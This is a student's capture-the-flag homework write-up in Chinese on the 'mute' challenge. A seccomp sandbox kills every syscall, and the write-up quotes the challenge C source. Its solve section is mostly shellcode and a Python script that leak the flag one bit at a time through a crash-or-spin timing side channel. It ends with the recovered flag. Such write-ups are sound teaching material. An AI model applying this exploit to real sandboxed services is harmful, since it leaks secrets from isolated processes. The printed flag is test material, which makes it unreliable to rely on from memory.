學號：415551013
姓名：呂安曦

# mute
## 題目

**mute**

「欸你沒開麥欸」
並附了 nc 連線和原始檔案 `chal.c`
## 分析
1. 程式啟動時把 Flag 讀入全域變數 `flag`
   ```c
   char flag[0x80];
	
	static void load_flag(void) {
	    int fd = open("/home/chal/flag.txt", O_RDONLY);
	    if (fd < 0) die("flag not found, contact admin");
	    if (read(fd, flag, sizeof(flag) - 1) <= 0)
	        die("flag read failed, contact admin");
	    close(fd);
	}
   ```
   `load_flag()` 在 `main()` 呼叫 `run_round()` 前執行 -> `fork()` 的子行程可以直接讀取 Flag
1. 主迴圈（1000 輪）簡化：
   ```c
   static void run_round(void) {
	    void *sc = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE | PROT_EXEC,
	                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	    ...
	    pid_t pid = fork();
	    ...
	    if (pid == 0) {
	        install_seccomp();
	        ((void (*)(void))sc)();
	        _exit(0);
	    }
	    ...
	    struct pollfd p = { .fd = pfd, .events = POLLIN };
	    if (poll(&p, 1, TIMEOUT_MS) == 0) kill(pid, SIGKILL);
	    ...
	}
   ```
   每輪
	- 開一塊「可讀可寫可執行」的記憶體
	- 使用者輸入 256 bytes 的 shellcode 進記憶體，`fork()` 出一個子行程去執行
	- 子行程在執行前先安裝 Seccomp
	  ```c
		static void install_seccomp(void) {
			struct sock_filter filter[] = {
				BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL_PROCESS),
			};
			struct sock_fprog prog = {
				.len = sizeof(filter) / sizeof(filter[0]),
				.filter = filter,
			};
			if (prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0)) _exit(1);
			if (syscall(SYS_seccomp, SECCOMP_SET_MODE_FILTER, 0, &prog)) 
				_exit(1);
		}
	  ```
	  所有 Syscall 都會導致子行程被終止
	- 父行程 200 毫秒後強制砍掉子行程 -> 可以從外部觀察每輪跑的時間是否滿 200ms 反推出 bit/byte 的值

## 解題
1. 【嘗試】確認 Seccomp
   ```bash
   python3 -c 'import sys; sys.stdout.buffer.write(b"\xc3" * 0x100)' > input.bin
   ```
   遇到 "Read-only file system" -> 改寫到 `/tmp` 再確認
   ```bash
   python3 -c 'import sys; sys.stdout.buffer.write(b"\xc3" * 0x100)' > /tmp/input.bin
   seccomp-tools dump -c "./chal < /tmp/input.bin"
   ```
   ![[HW3-1_seccomp.png]]
2. 檢查執行檔
   ![[HW3-1_checksec.png|439]]
   -> Flag 實際位址隨 ASLR 改變 -> 需要取得 PIE Base 和 offsets
3. 找 PIE base 和 offsets
	1. flag offset
	   ```bash
	   nm ./chal | grep ' flag$'
	   ```
	   結果：`0000000000004040 B flag` -> Flag 的 ELF 相對位移 = `0x4040`
	2. PIE Base
	   找到 `run_round()` 中執行 Shellcode 的地方
	   ```bash
	   objdump -d -M intel ./chal
	   ```
	   ![[HW3-1_Shellcode.png]]
	   CPU 執行 `call` 時，會把下一條指令的 Return Address 推入 Stack -> 取得 `PIE Base + 0x144d` 
	3. 將 rax 指向 flag
	   ```asm
	   mov rax, [rsp]
		sub rax, 0x144d
		add rax, 0x4040
	   ```

4. 逐 Bit 判斷
   ```python
   def test_bit(byte_index, bit_index, last_round=False):
	    mask = 1 << bit_index
	
	    sc = asm(f'''
	        mov rax, [rsp]
	        sub rax, {RET_OFFSET}
	        add rax, {FLAG_OFFSET}
	
	        mov bl, byte ptr [rax + {byte_index}]
	        test bl, {mask}
	        jnz slow
	    fast:
	        ud2
	    slow:
	        jmp slow
	    ''')
	
	    assert len(sc) <= SC_SIZE
	    sc = sc.ljust(SC_SIZE, b'\x90')
	
	    start = time.perf_counter()
	    r.send(sc)
	
	    if last_round:
	        r.recvuntil(b'bye\n')
	    else:
	        r.recvuntil(b'shellcode> ')
	
	    cost = time.perf_counter() - start
	    return int(cost > THRESHOLD)
   ```
   - `ud2`： x86-64 的非法指令，會觸發 `SIGILL`，使子行程立即終止 （快速結束）
   - `slow: \n jmp slow`：一直執行，直到父行程超過 `200 ms` 後終止（慢速結束）

-> 利用時間反推出 bit 的猜測值是否正確

5. 還原 flag
   ```python
   # 每個 byte 測 8 bits
	for byte_index in range(min(0x80, ROUNDS // 8)):
	    val = 0
	
	    for bit_index in range(8):
	        used_rounds += 1
	
	        bit = test_bit(
	            byte_index,
	            bit_index,
	            last_round=(used_rounds == ROUNDS)
	        )
	        val |= bit << bit_index
	
	    if val == 0:
	        break
	
	    flag.append(val)
	
	    print(f'flag[{byte_index:02d}] = 0x{val:02x} '
	          f'({chr(val) if 32 <= val <= 126 else "."})')
	
	    if val == ord('}'):
	        break
   ```


5. 結果
   ![[HW3-1_flag.png|536]]
   flag = `CTF{s1l3nc3_sp34k5_1n_m1ll1s3c0nd5}`






---
# pilot


